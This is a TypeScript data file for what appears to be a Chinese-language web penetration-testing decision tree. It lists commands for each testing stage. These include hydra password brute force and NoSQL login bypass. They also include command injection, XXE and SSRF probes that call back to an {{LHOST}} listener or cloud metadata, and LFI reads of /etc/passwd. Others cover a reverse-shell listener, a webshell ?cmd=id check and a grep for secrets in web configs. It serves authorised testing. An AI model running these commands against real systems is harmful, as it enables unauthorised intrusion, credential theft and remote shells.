export interface TreeCommand {
  label: string;
  cmd: string;
}

export interface TreeLeaf {
  id: string;
  title: string;
  /** 触发特征：终端/响应里看到什么时查这一项 */
  signal: string;
  prereq: string;
  desc: string;
  commands: TreeCommand[];
  look: string;
  fallback: string;
  output: string;
  risk: string;
  /** content/docs 中已存在的专题页；不存在则不填，不编造链接 */
  doc?: string;
  aliases: string[];
  /** Optional nested decision points; terminal items remain detail pages. */
  children?: TreeLeaf[];
}

export interface TreeBranch {
  id: string;
  title: string;
  subtitle: string;
  color: string;
  icon: 'radar' | 'folder' | 'key' | 'syringe' | 'file' | 'fork' | 'terminal';
  leaves: TreeLeaf[];
}

export const WEB_TREE: TreeBranch[] = [
  {
    id: 'recon',
    title: '侦察指纹',
    subtitle: '先认清目标是什么',
    color: '#6e8fe8',
    icon: 'radar',
    leaves: [
      {
        id: 'tech-stack',
        title: '技术栈识别',
        signal: 'Server 头 / Cookie 名',
        prereq: '目标 URL 可达',
        desc: '从响应头、Cookie 名和页面资源路径判断 Web 服务器、语言与框架，决定后续字典和漏洞方向。',
        commands: [
          { label: '响应头与 Cookie', cmd: 'curl -skI {{TARGET}}/' },
          { label: '指纹识别', cmd: 'whatweb -a 3 {{TARGET}}' },
        ],
        look: 'Server、X-Powered-By、Set-Cookie 名称（PHPSESSID / JSESSIONID / ASP.NET_SessionId）、静态资源路径中的框架痕迹。',
        fallback: '头被隐藏时看错误页样式、favicon 哈希和默认路径（/wp-login.php、/manager/html）反推。',
        output: '技术栈清单：服务器、语言、框架、CMS 及版本线索。',
        risk: '低。whatweb -a 3 会发额外请求，流量敏感时用 -a 1。',
        doc: '/docs/services/web-protocols/http',
        aliases: ['fingerprint', 'whatweb', '指纹', 'server'],
      },
      {
        id: 'headers-cookie',
        title: '响应头与 Cookie',
        signal: 'Cookie 缺 HttpOnly',
        prereq: '目标 URL 可达',
        desc: '检查安全响应头缺失与 Cookie 属性，判断会话劫持、点击劫持和缓存投毒面。',
        commands: [
          { label: '完整响应头', cmd: 'curl -sk -D - {{TARGET}}/ -o /dev/null' },
        ],
        look: '缺失的 CSP / X-Frame-Options / HSTS；Cookie 的 HttpOnly、Secure、SameSite、Path 与过期时间。',
        fallback: '头齐全则转查 Cookie 值本身是否可预测（时间戳、递增 ID、Base64 结构）。',
        output: '安全头缺失清单与会话 Cookie 属性记录。',
        risk: '低，只读请求。',
        aliases: ['header', 'cookie', 'csp', 'hsts'],
      },
      {
        id: 'vhost',
        title: '证书与虚拟主机',
        signal: '证书 SAN 含其他域名',
        prereq: '443 可达或已知 IP',
        desc: '从 TLS 证书 SAN 和 Host 头枚举同一 IP 上的其他站点，常藏管理后台或旧版本应用。',
        commands: [
          { label: '证书 SAN', cmd: "echo | openssl s_client -connect {{RHOST}}:443 -servername {{RHOST}} 2>/dev/null | openssl x509 -noout -text | grep -A1 'Subject Alternative Name'" },
          { label: '虚拟主机爆破', cmd: 'ffuf -u https://{{RHOST}}/ -H "Host: FUZZ.{{DOMAIN}}" -w /usr/share/seclists/Discovery/DNS/subdomains-top1million-5000.txt -fs <基线长度>' },
        ],
        look: 'SAN 中的内网域名、测试域名；不同 Host 返回的响应长度与标题差异。',
        fallback: '无差异时记录基线长度后换大字典，或查证书透明度日志（crt.sh）扩域名面。',
        output: '同 IP 站点清单与可疑子域名。',
        risk: '中。Host 爆破请求量大，先用小字典并限速。',
        aliases: ['vhost', 'san', 'certificate', '虚拟主机', '证书'],
      },
      {
        id: 'robots',
        title: 'robots 与站点地图',
        signal: 'robots.txt Disallow 路径',
        prereq: '目标 URL 可达',
        desc: 'robots.txt、sitemap.xml 与 .well-known 常直接暴露后台、备份和接口路径。',
        commands: [
          { label: 'robots / sitemap', cmd: 'curl -sk {{TARGET}}/robots.txt; curl -sk {{TARGET}}/sitemap.xml' },
          { label: 'well-known', cmd: 'curl -sk {{TARGET}}/.well-known/security.txt' },
        ],
        look: 'Disallow 的管理路径、sitemap 中的历史页面、security.txt 的联系与范围信息。',
        fallback: '无文件时转目录爆破，并留意响应是 404 还是统一软 404。',
        output: '路径线索清单，喂给内容发现分支。',
        risk: '低，只读请求。',
        aliases: ['robots', 'sitemap', 'well-known'],
      },
    ],
  },
  {
    id: 'discovery',
    title: '内容发现',
    subtitle: '找到没链接出来的面',
    color: '#4fb3a9',
    icon: 'folder',
    leaves: [
      {
        id: 'dir-brute',
        title: '目录与文件爆破',
        signal: '403 / 401 / 301 异常路径',
        prereq: '已知技术栈，选对扩展名',
        desc: '按技术栈选扩展名与字典爆破隐藏目录、备份文件和管理入口，先记录软 404 基线。',
        commands: [
          { label: '目录爆破', cmd: 'ffuf -u {{TARGET}}/FUZZ -w /usr/share/seclists/Discovery/Web-Content/raft-medium-directories.txt -mc 200,301,302,401,403 -t 40' },
          { label: '带扩展名', cmd: 'ffuf -u {{TARGET}}/FUZZ -w /usr/share/seclists/Discovery/Web-Content/raft-medium-files.txt -e .php,.bak,.old,.zip -mc 200,403' },
        ],
        look: '401/403 说明路径存在但受限；301 补斜杠后复查；备份文件（.bak/.old/.zip）直接下载分析。',
        fallback: '全是同一长度响应说明软 404，加 -fs 过滤基线长度；仍无果换大字典或递归已发现目录。',
        output: '隐藏路径清单与可下载文件。',
        risk: '中。请求量大，注意 WAF 封禁与限速。',
        aliases: ['ffuf', 'gobuster', 'dir', '目录', '爆破'],
      },
      {
        id: 'param-discovery',
        title: '参数发现',
        signal: '页面无参数但功能复杂',
        prereq: '已抓到目标请求',
        desc: '隐藏参数常通向调试开关、IDOR 和注入点；先从 JS 与历史请求收集，再爆破补充。',
        commands: [
          { label: '参数爆破', cmd: 'ffuf -u "{{TARGET}}/page?FUZZ=test" -w /usr/share/seclists/Discovery/Web-Content/burp-parameter-names.txt -fs <基线长度>' },
          { label: 'JS 中提取', cmd: "curl -sk {{TARGET}}/app.js | grep -oE '[?&][a-zA-Z_][a-zA-Z0-9_]*=' | sort -u" },
        ],
        look: '响应长度/状态变化的参数名；JS 里的接口路径、参数与硬编码密钥。',
        fallback: '无变化时换 POST 参数与 JSON 字段爆破，或用 Arjun 做智能探测。',
        output: '参数清单，标注每个参数影响的响应差异。',
        risk: '中。参数爆破可能触发业务逻辑，避开删除/支付类接口。',
        aliases: ['parameter', 'arjun', '参数'],
      },
      {
        id: 'source-leak',
        title: '备份与源码泄露',
        signal: '.git / .env / .zip 可访问',
        prereq: '目录爆破或路径猜测命中',
        desc: '.git、.env、备份压缩包和编辑器临时文件常直接给出源码、凭据与数据库连接串。',
        commands: [
          { label: '常见泄露路径', cmd: 'for p in .git/HEAD .env backup.zip www.zip .svn/entries; do echo "== $p"; curl -sk -o /dev/null -w "%{http_code} %{size_download}\\n" {{TARGET}}/$p; done' },
          { label: '拉取 git 仓库', cmd: 'git-dumper {{TARGET}}/.git/ ./dumped-repo' },
        ],
        look: '.git/HEAD 返回 ref: 即仓库可拉；.env 中的 DB 密码、APP_KEY、第三方 API 密钥。',
        fallback: '403 时试路径变形（/.git%2fHEAD、//.git/HEAD、/.git;/HEAD）绕过规则。',
        output: '源码或凭据，直接支撑后续认证与注入。',
        risk: '低到中。下载源码前确认授权范围。',
        aliases: ['git', 'env', 'backup', '源码泄露', '备份'],
      },
      {
        id: 'api-docs',
        title: 'API 文档面',
        signal: '/swagger /openapi.json 200',
        prereq: '目标 URL 可达',
        desc: 'Swagger/OpenAPI、GraphQL introspection 与 Postman 集合会整表暴露接口与参数。',
        commands: [
          { label: '常见文档路径', cmd: 'for p in swagger-ui.html openapi.json api-docs v2/api-docs .well-known/openapi; do echo "== $p"; curl -sk -o /dev/null -w "%{http_code}\\n" {{TARGET}}/$p; done' },
        ],
        look: '未授权接口、管理接口、带 id 参数的详情接口；文档与实际路由的差异。',
        fallback: '无文档时从 JS 和移动端流量提取接口清单，转逻辑与 API 分支逐个测授权。',
        output: '接口清单与未授权入口。',
        risk: '低，只读请求。',
        aliases: ['swagger', 'openapi', 'api', '文档'],
      },
    ],
  },
  {
    id: 'auth',
    title: '认证与会话',
    subtitle: '登录面与令牌',
    color: '#d9a441',
    icon: 'key',
    leaves: [
      {
        id: 'user-enum',
        title: '用户枚举',
        signal: '登录错误消息不一致',
        prereq: '存在登录/找回密码功能',
        desc: '比较不存在用户与错误密码的响应消息、长度、状态码和时延，确认可枚举性。',
        commands: [
          { label: '响应差异对比', cmd: "curl -sk {{TARGET}}/login -d 'username=nosuchuser&password=x' | md5sum; curl -sk {{TARGET}}/login -d 'username={{USER}}&password=x' | md5sum" },
        ],
        look: '“用户不存在”与“密码错误”的文案差异、响应长度差、找回密码的提示差异。',
        fallback: '文案一致时测时延差与注册页“用户名已存在”提示。',
        output: '可枚举结论与有效用户名清单。',
        risk: '低。注意触发账户锁定计数。',
        doc: '/docs/web/authentication/login-testing',
        aliases: ['enum', '枚举', 'login', '登录'],
      },
      {
        id: 'weak-password',
        title: '弱口令与锁定策略',
        signal: '无验证码 / 无锁定',
        prereq: '已有用户名或默认账户面',
        desc: '先测锁定与限速策略，再对默认凭据和弱口令做小规模验证，避免锁死真实账户。',
        commands: [
          { label: '锁定策略探测', cmd: 'for i in $(seq 1 6); do curl -sk -o /dev/null -w "%{http_code} " {{TARGET}}/login -d "username={{USER}}&password=wrong$i"; done; echo' },
          { label: '小字典验证', cmd: 'hydra -l {{USER}} -P /usr/share/seclists/Passwords/Common-Credentials/10k-most-common.txt {{RHOST}} http-post-form "/login:username=^USER^&password=^PASS^:F=Invalid" -t 4' },
        ],
        look: '第几次失败触发锁定/验证码；默认账户（admin/admin、产品默认口令）是否可用。',
        fallback: '有锁定则转密码喷洒：少量常见密码横扫多用户，间隔拉长。',
        output: '锁定策略记录与可用凭据（如有）。',
        risk: '高。可能锁账户，先用自有测试账户摸清策略。',
        doc: '/docs/web/authentication/login-testing',
        aliases: ['hydra', 'brute', '弱口令', '锁定', 'spray'],
      },
      {
        id: 'jwt',
        title: 'JWT 校验',
        signal: 'Authorization: Bearer eyJ…',
        prereq: '已拿到一枚 JWT',
        desc: '解码头部与载荷，依次测 alg=none、弱密钥爆破、kid 注入和过期/签名校验缺失。',
        commands: [
          { label: '解码', cmd: 'echo <token> | cut -d. -f1,2 | tr "." "\\n" | while read p; do echo "$p" | base64 -d 2>/dev/null; echo; done' },
          { label: '弱密钥爆破', cmd: 'hashcat -m 16500 <token> /usr/share/wordlists/rockyou.txt' },
        ],
        look: 'alg 是否可改 none；载荷中的 role/user_id 是否可篡改；签名是否真校验（改一字节看响应）。',
        fallback: '密钥强则查 kid 路径穿越、jku/x5u 外部密钥注入。',
        output: '可伪造令牌或校验缺陷结论。',
        risk: '低。爆破离线进行，不打目标。',
        aliases: ['jwt', 'token', 'bearer', '令牌'],
      },
      {
        id: 'session',
        title: '会话固定与重置',
        signal: '登录后 Session ID 不变',
        prereq: '可登录测试账户',
        desc: '检查登录前后 Session ID 是否轮换、登出是否失效、密码重置令牌是否可预测或可复用。',
        commands: [
          { label: '登录前后对比', cmd: 'curl -sk -c /tmp/c.txt {{TARGET}}/login -o /dev/null; grep -i session /tmp/c.txt; curl -sk -b /tmp/c.txt -c /tmp/c.txt {{TARGET}}/login -d "username={{USER}}&password=<pass>" -o /dev/null; grep -i session /tmp/c.txt' },
        ],
        look: '登录后 ID 未变（固定）、登出后旧 ID 仍可用、重置链接令牌长度与熵、重置后旧会话是否失效。',
        fallback: '会话健全则转查并发会话限制与异地登录提醒，记录为加固项。',
        output: '会话生命周期缺陷清单。',
        risk: '低。用自有账户测试。',
        aliases: ['session', '会话', 'reset', '重置'],
      },
    ],
  },
  {
    id: 'injection',
    title: '注入',
    subtitle: '输入进入解释器',
    color: '#e07a5f',
    icon: 'syringe',
    leaves: [
      {
        id: 'sqli',
        title: 'SQL 注入',
        signal: "单引号触发 SQL 报错",
        prereq: '参数参与数据库查询',
        desc: '先用引号与布尔条件确认注入上下文，再判断数据库类型与可控输出位置，最后工具化提取。',
        commands: [
          { label: '布尔验证', cmd: "curl -sk \"{{TARGET}}/item?id=1 AND 1=1\" | md5sum; curl -sk \"{{TARGET}}/item?id=1 AND 1=2\" | md5sum" },
          { label: 'sqlmap 验证', cmd: "sqlmap -u \"{{TARGET}}/item?id=1\" --batch --level 2 --risk 1" },
        ],
        look: '真/假条件响应差异、数据库报错原文、时间延迟是否可控。',
        fallback: '无回显转盲注（布尔/时间）；WAF 拦截时换编码与注释符绕过。',
        output: '注入点、数据库类型、可提取数据范围。',
        risk: '中。sqlmap 默认会发大量请求，先手工确认再跑。',
        doc: '/docs/web/injection/sql-injection',
        aliases: ['sqli', 'sqlmap', 'sql', '注入'],
      },
      {
        id: 'nosql',
        title: 'NoSQL 注入',
        signal: 'JSON 参数 / MongoDB 报错',
        prereq: '接口接受 JSON 或数组参数',
        desc: '用操作符注入（$ne、$gt、$regex）绕过登录或逐字提取数据。',
        commands: [
          { label: '登录绕过验证', cmd: "curl -sk {{TARGET}}/login -H 'Content-Type: application/json' -d '{\"username\":{\"$ne\":null},\"password\":{\"$ne\":null}}'" },
        ],
        look: '操作符被当作查询条件执行（登录成功或响应变化）；$regex 逐字匹配的响应差异。',
        fallback: 'JSON 被过滤时试表单数组参数 username[$ne]=x。',
        output: '注入点与可提取字段。',
        risk: '中。绕过登录前确认授权范围。',
        aliases: ['nosql', 'mongodb', '$ne'],
      },
      {
        id: 'command-injection',
        title: '命令注入',
        signal: 'ping / 转换类功能带参数',
        prereq: '功能疑似调用系统命令',
        desc: '在诊断、文件转换、图片处理等功能后拼接命令分隔符，用时延或带外回调确认执行。',
        commands: [
          { label: '时延确认', cmd: "curl -sk \"{{TARGET}}/ping?host=127.0.0.1;sleep+5\" -o /dev/null -w '%{time_total}\\n'" },
          { label: '带外确认', cmd: "curl -sk \"{{TARGET}}/ping?host=127.0.0.1;curl+http://{{LHOST}}:{{LPORT}}/hit\"" },
        ],
        look: '响应时延随 sleep 变化；监听端收到回调；输出中混入命令结果。',
        fallback: '分隔符被过滤时换 |、&&、$()、反引号与换行符。',
        output: '命令执行点与运行用户。',
        risk: '高。只用无害确认命令，不做破坏性操作。',
        aliases: ['rce', 'command', '命令注入', 'ping'],
      },
      {
        id: 'ssti',
        title: 'SSTI 模板注入',
        signal: '{{7*7}} 返回 49',
        prereq: '输入被渲染进页面',
        desc: '用数学表达式探针确认模板引擎，再按引擎（Jinja2/Twig/Freemarker）走沙箱逃逸链。',
        commands: [
          { label: '探针', cmd: "curl -sk \"{{TARGET}}/search?q={{7*7}}\" | grep -o 49" },
          { label: '区分引擎', cmd: "curl -sk \"{{TARGET}}/search?q={{7*'7'}}\" | grep -oE '49|7777777'" },
        ],
        look: '49 说明服务端求值；49 与 7777777 区分 Jinja2 与 Twig。',
        fallback: '花括号被过滤时换 ${}、#{}、<%= %> 等其他引擎语法。',
        output: '模板引擎类型与注入上下文。',
        risk: '中。逃逸链执行前先确认授权。',
        aliases: ['ssti', 'template', 'jinja', '模板'],
      },
      {
        id: 'xxe',
        title: 'XXE 外部实体',
        signal: '接口接受 XML / SVG 上传',
        prereq: '存在 XML 解析入口',
        desc: '在 XML 中定义外部实体读本地文件或发起 SSRF，先用带外回调确认解析器行为。',
        commands: [
          { label: '带外确认', cmd: "curl -sk {{TARGET}}/api/import -H 'Content-Type: application/xml' -d '<?xml version=\"1.0\"?><!DOCTYPE r [<!ENTITY x SYSTEM \"http://{{LHOST}}:{{LPORT}}/xxe\">]><r>&x;</r>'" },
        ],
        look: '监听端收到请求说明外部实体被解析；报错中是否回显文件内容。',
        fallback: '外部实体被禁时测参数实体与本地 DTD 重定义。',
        output: 'XXE 确认与可读文件范围。',
        risk: '中。读文件只取证明性内容。',
        aliases: ['xxe', 'xml', 'entity'],
      },
    ],
  },
  {
    id: 'file-request',
    title: '文件与请求',
    subtitle: '上传、包含与代发',
    color: '#9b7ede',
    icon: 'file',
    leaves: [
      {
        id: 'upload',
        title: '文件上传',
        signal: '头像 / 附件上传点',
        prereq: '存在上传功能',
        desc: '依次测扩展名黑名单、Content-Type、双扩展名与 .htaccess，确认文件落点与可访问性。',
        commands: [
          { label: '探针上传', cmd: "curl -sk {{TARGET}}/upload -F 'file=@probe.php;type=image/png'" },
          { label: '双扩展名', cmd: "curl -sk {{TARGET}}/upload -F 'file=@probe.php.jpg;type=image/jpeg'" },
        ],
        look: '返回的文件 URL 与存储路径；上传后是否可直接访问并执行。',
        fallback: '扩展名严控时转 SVG/HTML 存储型 XSS 或压缩包路径穿越（Zip Slip）。',
        output: '可执行文件落点或上传限制结论。',
        risk: '高。探针只放无害标记，验证后清理。',
        aliases: ['upload', '上传', 'webshell'],
      },
      {
        id: 'lfi',
        title: '文件包含 LFI/RFI',
        signal: '?page= / ?file= 参数',
        prereq: '参数决定加载文件',
        desc: '用路径穿越读 /etc/passwd 确认包含，再试 php://filter 读源码、日志投毒转 RCE。',
        commands: [
          { label: '穿越确认', cmd: "curl -sk \"{{TARGET}}/index.php?page=../../../../etc/passwd\" | head -3" },
          { label: '读源码', cmd: "curl -sk \"{{TARGET}}/index.php?page=php://filter/convert.base64-encode/resource=config\" | base64 -d | head" },
        ],
        look: 'passwd 内容回显；base64 解码出 PHP 源码与数据库凭据。',
        fallback: '后缀被拼接时试空字节（旧 PHP）、路径截断与编码绕过。',
        output: '可读文件与源码凭据。',
        risk: '中。只读证明性文件。',
        aliases: ['lfi', 'rfi', 'include', '包含'],
      },
      {
        id: 'ssrf',
        title: 'SSRF',
        signal: 'URL 导入 / Webhook / 预览',
        prereq: '服务端按用户 URL 发请求',
        desc: '用带外回调确认服务端请求，再探测内网地址与云元数据端点。',
        commands: [
          { label: '带外确认', cmd: "curl -sk \"{{TARGET}}/fetch?url=http://{{LHOST}}:{{LPORT}}/ssrf\"" },
          { label: '元数据探测', cmd: "curl -sk \"{{TARGET}}/fetch?url=http://169.254.169.254/latest/meta-data/\"" },
        ],
        look: '监听端收到服务端 IP 的请求；内网端口响应差异；元数据返回内容。',
        fallback: '内网被拦时试 0x7f.0.0.1、2130706433、DNS 重绑定与重定向跳转。',
        output: 'SSRF 确认与可达内网范围。',
        risk: '高。元数据凭据只取证明，不外带使用。',
        doc: '/docs/web/server-side/ssrf',
        aliases: ['ssrf', 'webhook', 'metadata'],
      },
      {
        id: 'traversal',
        title: '路径穿越',
        signal: '?file=../ 读到上级目录',
        prereq: '文件下载/读取参数',
        desc: '下载类参数用 ../ 逐级穿越读配置文件，注意编码与绝对路径两种形态。',
        commands: [
          { label: '穿越读取', cmd: "curl -sk \"{{TARGET}}/download?file=../../../../etc/passwd\" | head -3" },
          { label: '编码绕过', cmd: "curl -sk \"{{TARGET}}/download?file=..%2f..%2f..%2fetc%2fpasswd\" | head -3" },
        ],
        look: 'passwd 或应用配置回显；错误消息泄露的真实路径。',
        fallback: '被过滤时试双重编码、....//、绝对路径直接读。',
        output: '可读文件清单与配置凭据。',
        risk: '中。只读证明性文件。',
        aliases: ['traversal', '穿越', 'download'],
      },
    ],
  },
  {
    id: 'logic-api',
    title: '逻辑与 API',
    subtitle: '授权与业务规则',
    color: '#4fa3c4',
    icon: 'fork',
    leaves: [
      {
        id: 'idor',
        title: 'IDOR 越权',
        signal: 'URL 中递增的对象 ID',
        prereq: '两个不同权限测试账户',
        desc: '用低权限账户替换对象 ID 访问他人数据，区分不可见、不存在与拒绝三种响应。',
        commands: [
          { label: '换 ID 对比', cmd: "curl -sk {{TARGET}}/api/orders/1001 -H 'Authorization: Bearer <低权限token>'; curl -sk {{TARGET}}/api/orders/1002 -H 'Authorization: Bearer <低权限token>'" },
        ],
        look: '他人订单/资料完整返回；列表与详情接口授权是否一致；写操作是否同样越权。',
        fallback: 'ID 为 UUID 时从列表、分享链接和历史响应收集他人 ID 再测。',
        output: '越权接口清单与受影响数据范围。',
        risk: '中。只用测试账户数据验证。',
        doc: '/docs/web/access-control/idor',
        aliases: ['idor', 'bola', '越权'],
      },
      {
        id: 'xss',
        title: 'XSS 跨站脚本',
        signal: '输入原样回显进 HTML',
        prereq: '输入点与输出位置',
        desc: '先用无害标记确认回显上下文（HTML/属性/JS/DOM），再按上下文构造探针。',
        commands: [
          { label: '回显定位', cmd: "curl -sk \"{{TARGET}}/search?q=secindexprobe123\" | grep -o '.\\{0,40\\}secindexprobe123.\\{0,40\\}'" },
        ],
        look: '标记出现的上下文与转义情况；存储型在哪些页面触发；CSP 是否限制内联脚本。',
        fallback: '被转义时查 DOM sink（innerHTML、document.write）与富文本编辑器。',
        output: 'XSS 类型、上下文与触发页面。',
        risk: '中。探针用无害标记，不窃取真实会话。',
        doc: '/docs/web/client-side/xss',
        aliases: ['xss', '跨站', 'dom'],
      },
      {
        id: 'graphql',
        title: 'GraphQL',
        signal: '/graphql 返回 data/errors',
        prereq: 'GraphQL 端点可达',
        desc: '先 introspection 拉全 schema，再测未授权字段、批量查询与别名爆破。',
        commands: [
          { label: 'Introspection', cmd: "curl -sk {{TARGET}}/graphql -H 'Content-Type: application/json' -d '{\"query\":\"{__schema{types{name}}}\"}'" },
        ],
        look: 'schema 中的管理字段、用户字段；未登录可查的 query/mutation。',
        fallback: 'introspection 关闭时用字段建议报错与 clairvoyance 枚举 schema。',
        output: 'schema 清单与未授权操作。',
        risk: '低到中。批量查询注意限速。',
        aliases: ['graphql', 'introspection'],
      },
      {
        id: 'csrf-cors',
        title: 'CSRF 与 CORS',
        signal: '状态变更无 token / ACAO 反射',
        prereq: '已登录测试账户',
        desc: '检查状态变更请求有无 CSRF token 与 SameSite；CORS 是否反射任意 Origin 并允许凭据。',
        commands: [
          { label: 'CORS 反射', cmd: "curl -sk {{TARGET}}/api/me -H 'Origin: https://evil.example' -D - -o /dev/null | grep -i access-control" },
        ],
        look: 'Access-Control-Allow-Origin 反射 evil.example 且 Allow-Credentials: true；改密/转账请求无 token。',
        fallback: '有 token 时测 token 是否与会话绑定、能否跨账户复用。',
        output: 'CSRF/CORS 缺陷与可利用操作。',
        risk: '低。用自有账户验证。',
        aliases: ['csrf', 'cors', '跨站请求'],
      },
    ],
  },
  {
    id: 'rce-creds',
    title: 'RCE 与凭据',
    subtitle: '落地与下一步入口',
    color: '#7fb069',
    icon: 'terminal',
    leaves: [
      {
        id: 'reverse-shell',
        title: '反弹 Shell 与稳定化',
        signal: '已确认命令执行',
        prereq: 'RCE 点 + 监听端',
        desc: '起监听后触发反弹，拿到 shell 先稳定化终端并确认用户、主机与网络位置。',
        commands: [
          { label: '监听', cmd: 'nc -lvnp {{LPORT}}' },
          { label: '稳定化', cmd: "python3 -c 'import pty;pty.spawn(\"/bin/bash\")'; export TERM=xterm; stty rows 40 cols 160" },
        ],
        look: 'id、hostname、ip a 输出；当前用户权限与可达内网段。',
        fallback: '出站被拦时试 DNS/ICMP 通道或 Webshell 单命令模式。',
        output: '交互 shell 与主机基本信息。',
        risk: '高。确认授权与清理计划后再落地。',
        aliases: ['shell', 'reverse', '反弹', 'nc'],
      },
      {
        id: 'webshell',
        title: 'Webshell 落地',
        signal: '上传文件可执行',
        prereq: '上传点 + 可访问路径',
        desc: '最小探针确认执行后，用单命令模式收集信息，避免长期驻留文件。',
        commands: [
          { label: '执行确认', cmd: "curl -sk \"{{TARGET}}/uploads/probe.php?cmd=id\"" },
        ],
        look: 'id 输出与 Web 服务器运行用户；文件是否被杀软/监控清除。',
        fallback: '执行被禁时查 .htaccess、user.ini 等配置覆盖方式。',
        output: '命令执行通道与运行用户。',
        risk: '高。验证后删除探针文件。',
        aliases: ['webshell', 'shell', '落地'],
      },
      {
        id: 'config-creds',
        title: '配置与凭据搜集',
        signal: '已读源码 / 已有 shell',
        prereq: '源码或 shell 访问',
        desc: '在应用配置、环境变量和备份中找数据库密码、API 密钥与可复用凭据。',
        commands: [
          { label: '配置搜集', cmd: "grep -RInE 'password|passwd|secret|api[_-]?key' /var/www/html --include='*.php' --include='*.env' --include='*.ini' 2>/dev/null | head -40" },
        ],
        look: 'DB 连接串、JWT 密钥、第三方服务密钥；凭据是否可用于 SSH/数据库/后台。',
        fallback: '无明文时查进程环境、历史命令与同机其他应用配置。',
        output: '凭据清单与可复用范围。',
        risk: '中。凭据只记录必要信息。',
        aliases: ['credentials', '凭据', 'config', '密码'],
      },
      {
        id: 'privesc-entry',
        title: '提权入口判断',
        signal: '低权限 shell 已拿到',
        prereq: 'Linux 或 Windows shell',
        desc: '快速判断提权面：sudo 权限、SUID、内核版本与可写服务，决定转 Linux/Windows 决策树。',
        commands: [
          { label: 'Linux 快速面', cmd: 'id; sudo -n -l 2>/dev/null; uname -a; find / -perm -4000 -type f 2>/dev/null | head -20' },
          { label: 'Windows 快速面', cmd: 'whoami /priv; systeminfo | findstr /B /C:"OS Name" /C:"OS Version"' },
        ],
        look: 'NOPASSWD sudo 条目、异常 SUID、SeImpersonatePrivilege、老旧内核版本。',
        fallback: '无明显入口时跑 linpeas/winpeas 全量枚举再判断。',
        output: '提权方向结论，转对应专业决策树。',
        risk: '低，只读枚举。',
        aliases: ['privesc', 'sudo', 'suid', '提权'],
      },
    ],
  },
];

export const SPECIALTIES = [
  { id: 'web', label: 'Web 渗透测试', enabled: true },
  { id: 'linux', label: 'Linux 提权', enabled: false },
  { id: 'windows', label: 'Windows 提权', enabled: false },
  { id: 'ad', label: 'AD 域渗透', enabled: false },
  { id: 'internal', label: '内网横向', enabled: false },
] as const;

export function findLeaf(leafId: string): { branch: TreeBranch; leaf: TreeLeaf; path: string[]; ancestorIds: string[] } | null {
  for (const branch of WEB_TREE) {
    const visit = (
      items: TreeLeaf[],
      path: string[],
      ancestorIds: string[],
    ): { branch: TreeBranch; leaf: TreeLeaf; path: string[]; ancestorIds: string[] } | null => {
      for (const item of items) {
        const nextPath = [...path, item.title];
        if (item.id === leafId && !item.children?.length) {
          return { branch, leaf: item, path: nextPath, ancestorIds };
        }
        if (item.children?.length) {
          const found = visit(item.children, nextPath, [...ancestorIds, item.id]);
          if (found) return found;
        }
      }
      return null;
    };
    const found = visit(branch.leaves, [branch.title], [branch.id]);
    if (found) return found;
  }
  return null;
}

export function getTerminalLeaves(items: TreeLeaf[]): TreeLeaf[] {
  return items.flatMap((item) =>
    item.children?.length ? getTerminalLeaves(item.children) : [item],
  );
}

export function getExpandableIds(): string[] {
  const ids: string[] = [];
  const visit = (items: TreeLeaf[]) => {
    for (const item of items) {
      if (item.children?.length) {
        ids.push(item.id);
        visit(item.children);
      }
    }
  };
  for (const branch of WEB_TREE) {
    ids.push(branch.id);
    visit(branch.leaves);
  }
  return ids;
}
